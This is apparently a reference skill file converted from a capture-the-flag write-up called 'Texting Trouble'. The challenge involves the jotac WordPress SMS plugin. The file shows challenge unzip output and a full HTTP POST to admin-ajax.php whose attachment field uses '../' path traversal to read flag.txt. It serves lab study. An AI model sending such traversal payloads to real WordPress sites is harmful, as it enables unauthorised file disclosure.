---
id: challenge-texting-trouble-63dc60
name: Texting Trouble
description: 19 solves / 676 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: web
triggers: [texting trouble, file_upload, unknown, texting, trouble]
tools: [file, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-aa2d80e81e8a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Texting Trouble

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-aa2d80e81e8a.json` (`TECH-25CD6532209CB42E`)
**Source validation:** `imported`

## When to use

- Texting Trouble
- file_upload
- Unknown

## Steps

### 1. Enumeration

In this challenge, we can download a file: After reading the source code a bit, this plugin, jotac, is kind of complex. Overall, this plugin is to automate SMS campaign, such as sending SMS messages to someone. First off, what's our objective in this challenge? Where's the flag? When we extracted the zip file, we can see that the flag file is in challenge-custom/flag.txt. Hmm... Maybe we need to somehow read the flag file or Remote Code Execution (RCE)? Let's find out! Due to the complexity of t

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Texting-Trouble)-[2024.09.22|17:47:22(HKT)] └> file attachment.zip attachment.zip: Zip archive data, at least v2.0 to extract, compression method=deflate ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Texting-Trouble)-[2024.09.22|17:47:24(HKT)] └> unzip attachment.zip Archive: attachment.zip inflating: .env extracting: challenge-custom/flag.txt creating: challenge-custom/jotac/ [..] inflating: docker-compose.yml inflating: Dock

### 2. Exploitation

Armed with above information, we can send the following HTTP POST request to get the flag! Flag: <REDACTED_FLAG> Documented artifact: POST /wp-admin/admin-ajax.php HTTP/1.1 Host: {target_ip}:9092 Content-Type: application/x-www-form-urlencoded Content-Length: 198 action=send_message&sec=6AGmIzDZktwJCaQt&formdata=jotac-plugin-messages%5bjot-message%5d%3danything%26jotac-plugin-messages%5bjot-attachment%5d%3d..%2f..%2f..%2f..%2f..%2f..%2fflag.txt&level=verbose

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
